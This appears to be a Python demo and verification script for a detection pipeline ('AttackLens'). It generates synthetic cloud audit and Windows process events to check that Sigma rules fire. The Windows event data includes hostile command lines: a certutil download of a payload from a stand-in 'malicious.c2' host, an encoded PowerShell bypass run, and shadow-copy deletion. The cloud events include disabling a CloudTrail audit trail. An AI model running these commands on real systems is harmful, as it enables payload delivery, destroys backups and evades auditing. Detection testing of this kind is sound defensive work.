"""Live Demonstration & Verification Script for Cloud Logs and Sigma Rules Triggering.

Generates:
1. Multi-Cloud Telemetry (AWS CloudTrail, Azure Monitor, GCP Audit)
2. Windows & PowerShell Sigma Trigger Events (Certutil download, encoded PowerShell, Shadow copy deletion)
Executes the full AttackLens engine and proves:
- Cloud connectors and native cloud detection
- Real SigmaHQ rules firing and generating alerts
- Correlation into multi-stage attack incidents
"""

from __future__ import annotations

import json
import logging
import os
import shutil
import sys
import time
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "backend"))

from attacklens.run import main as run_pipeline

logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")
log = logging.getLogger("cloud_sigma_verify")


def generate_cloud_and_sigma_dataset(raw_dir: Path) -> int:
    """Generate sample cloud audit logs and Windows/Sigma attack logs."""
    raw_dir.mkdir(parents=True, exist_ok=True)
    t0 = 1792807200000  # Epoch ms base (2026-10-24)

    # 1. AWS CloudTrail Audit Events
    aws_events = [
        # AWS Admin Policy Attached (Cloud detection)
        {
            "eventVersion": "1.09", "eventTime": "2026-10-24T02:10:00Z",
            "eventSource": "iam.amazonaws.com", "eventName": "AttachUserPolicy",
            "awsRegion": "us-east-1", "sourceIPAddress": "198.51.100.42",
            "userIdentity": {"type": "IAMUser", "userName": "attacker_dev", "arn": "arn:aws:iam::123456789012:user/attacker_dev"},
            "requestParameters": {"userName": "attacker_dev", "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess"},
            "responseElements": None, "eventID": "aws-ev-001", "eventType": "AwsApiCall"
        },
        # AWS Trail Tamper (Disabling logging)
        {
            "eventVersion": "1.09", "eventTime": "2026-10-24T02:15:00Z",
            "eventSource": "cloudtrail.amazonaws.com", "eventName": "StopLogging",
            "awsRegion": "us-east-1", "sourceIPAddress": "198.51.100.42",
            "userIdentity": {"type": "IAMUser", "userName": "attacker_dev", "arn": "arn:aws:iam::123456789012:user/attacker_dev"},
            "requestParameters": {"name": "prod-audit-trail"},
            "responseElements": None, "eventID": "aws-ev-002", "eventType": "AwsApiCall"
        }
    ]
    aws_file = raw_dir / "cloudtrail_audit.jsonl"
    with aws_file.open("w", encoding="utf-8") as f:
        for ev in aws_events:
            f.write(json.dumps(ev) + "\n")

    # 2. Azure Entra ID / Activity Events
    azure_events = [
        # Sign-in brute force / MFA fatigue
        {
            "TenantId": "72f988bf-86f1-41af-91ab-2d7cd011db47", "TimeGenerated": "2026-10-24T02:20:00Z",
            "OperationName": "Sign-in activity", "Category": "SignInLogs", "ResultType": "50074",
            "UserPrincipalName": "victim_admin@corp.onmicrosoft.com", "AppDisplayName": "Azure Portal",
            "IPAddress": "203.0.113.15", "ConditionalAccessStatus": "failure",
            "LocationDetails": {"countryOrRegion": "RO", "geoCoordinates": {"latitude": 44.43, "longitude": 26.10}},
            "Type": "SigninLogs", "Id": "az-si-001"
        },
        {
            "TenantId": "72f988bf-86f1-41af-91ab-2d7cd011db47", "TimeGenerated": "2026-10-24T02:21:00Z",
            "OperationName": "Sign-in activity", "Category": "SignInLogs", "ResultType": "0",
            "UserPrincipalName": "victim_admin@corp.onmicrosoft.com", "AppDisplayName": "Azure Portal",
            "IPAddress": "203.0.113.15", "ConditionalAccessStatus": "success",
            "LocationDetails": {"countryOrRegion": "RO", "geoCoordinates": {"latitude": 44.43, "longitude": 26.10}},
            "Type": "SigninLogs", "Id": "az-si-002"
        }
    ]
    az_file = raw_dir / "azure_monitor.jsonl"
    with az_file.open("w", encoding="utf-8") as f:
        for ev in azure_events:
            f.write(json.dumps(ev) + "\n")

    # 3. Windows Process Creation Logs (Sigma Targets)
    # Formatted to trigger exact SigmaHQ rules:
    # - Suspicious Certutil Download (Sigma proc_creation_win_certutil_download)
    # - PowerShell Encoded Command (Sigma proc_creation_win_powershell_encoded_cmd)
    # - Shadow Copies Deletion via VSSAdmin (Sigma proc_creation_win_vssadmin_delete_shadow_copies)
    # - Discovery via Whoami (Sigma proc_creation_win_whoami_execution)
    windows_events = [
        {
            "EventID": 4688, "TimeCreated": "2026-10-24T02:25:00Z",
            "Computer": "DC01.corp.internal", "TargetUserName": "SYSTEM",
            "NewProcessName": "C:\\Windows\\System32\\whoami.exe",
            "CommandLine": "whoami /all",
            "ParentProcessName": "C:\\Windows\\System32\\cmd.exe",
            "Channel": "Security"
        },
        {
            "EventID": 4688, "TimeCreated": "2026-10-24T02:26:00Z",
            "Computer": "DC01.corp.internal", "TargetUserName": "Administrator",
            "NewProcessName": "C:\\Windows\\System32\\certutil.exe",
            "CommandLine": "certutil.exe -urlcache -split -f http://malicious.c2/payload.exe C:\\ProgramData\\payload.exe",
            "ParentProcessName": "C:\\Windows\\System32\\cmd.exe",
            "Channel": "Security"
        },
        {
            "EventID": 4688, "TimeCreated": "2026-10-24T02:27:00Z",
            "Computer": "DC01.corp.internal", "TargetUserName": "Administrator",
            "NewProcessName": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "CommandLine": "powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -enc SQBuAHYAbwBrAGUALQBNAGkAbQBpAGsAYQB0AHoA",
            "ParentProcessName": "C:\\ProgramData\\payload.exe",
            "Channel": "Security"
        },
        {
            "EventID": 4688, "TimeCreated": "2026-10-24T02:28:00Z",
            "Computer": "DC01.corp.internal", "TargetUserName": "Administrator",
            "NewProcessName": "C:\\Windows\\System32\\vssadmin.exe",
            "CommandLine": "vssadmin.exe delete shadows /all /quiet",
            "ParentProcessName": "C:\\ProgramData\\payload.exe",
            "Channel": "Security"
        }
    ]
    win_file = raw_dir / "windows_security_events.jsonl"
    with win_file.open("w", encoding="utf-8") as f:
        for ev in windows_events:
            f.write(json.dumps(ev) + "\n")

    total = len(aws_events) + len(azure_events) + len(windows_events)
    log.info("Generated %d synthetic cloud and Sigma target events in %s", total, raw_dir)
    return total


def main() -> int:
    log.info("======================================================================")
    log.info("CLOUD LOGS & SIGMA RULES VERIFICATION RUNNER")
    log.info("======================================================================")

    test_raw = REPO_ROOT / "data" / "raw" / "demo_cloud_sigma"
    test_out = REPO_ROOT / "data" / "out" / "demo_cloud_sigma_out"

    if test_out.exists():
        shutil.rmtree(test_out)
    test_out.mkdir(parents=True, exist_ok=True)

    count = generate_cloud_and_sigma_dataset(test_raw)

    log.info("Executing AttackLens full 9-stage kill chain engine...")
    t0 = time.perf_counter()

    old_argv = sys.argv
    sys.argv = ["attacklens.run", "--raw", str(test_raw), "--out", str(test_out)]
    try:
        rc = run_pipeline() or 0
    finally:
        sys.argv = old_argv

    wall_s = round(time.perf_counter() - t0, 3)
    log.info("Pipeline completed in %.2f seconds (exit code: %d)", wall_s, rc)

    # Inspect detect stage output and sigma coverage
    metrics_path = test_out / "run_metrics.json"
    metrics = json.loads(metrics_path.read_text(encoding="utf-8")) if metrics_path.exists() else {}

    # Inspect generated incidents
    incidents = []
    inc_dir = test_out / "incidents"
    if inc_dir.exists():
        for f in inc_dir.glob("*.json"):
            incidents.append(json.loads(f.read_text(encoding="utf-8")))

    log.info("\n" + "=" * 70)
    log.info("DETECTION & SIGMA VERIFICATION SUMMARY")
    log.info("=" * 70)
    log.info("Total Events Processed: %d", metrics.get("rows_in", count))
    log.info("Total Alert Count:      %d", metrics.get("alerts_total", 0))

    sigma_metrics = metrics.get("sigma", {})
    log.info("Sigma Rules Evaluated:  %d", sigma_metrics.get("rules", 0))
    log.info("Sigma Alerts Fired:     %d", sigma_metrics.get("alerts", 0))

    log.info("Correlated Incidents:   %d", len(incidents))
    for inc in incidents:
        log.info("-> Incident [%s] Risk Score: %d | Tactics: %s",
                 inc.get("id"), inc.get("risk", 0), ", ".join(inc.get("tactics", [])))
        for ep in inc.get("backbone", []):
            log.info("   [Tactic: %-20s] Rule: %-30s | Host/User: %s",
                     ep.get("tactic", ""), ep.get("rule", ""), ep.get("user") or ep.get("host") or "")

    # Save summary report
    summary = {
        "wall_seconds": wall_s,
        "events_count": count,
        "metrics": metrics,
        "incidents": incidents
    }
    report_file = REPO_ROOT / "reports" / "cloud_sigma_verification_report.json"
    report_file.parent.mkdir(parents=True, exist_ok=True)
    report_file.write_text(json.dumps(summary, indent=2), encoding="utf-8")
    log.info("Detailed report saved to: %s", report_file)
    return rc


if __name__ == "__main__":
    sys.exit(main())
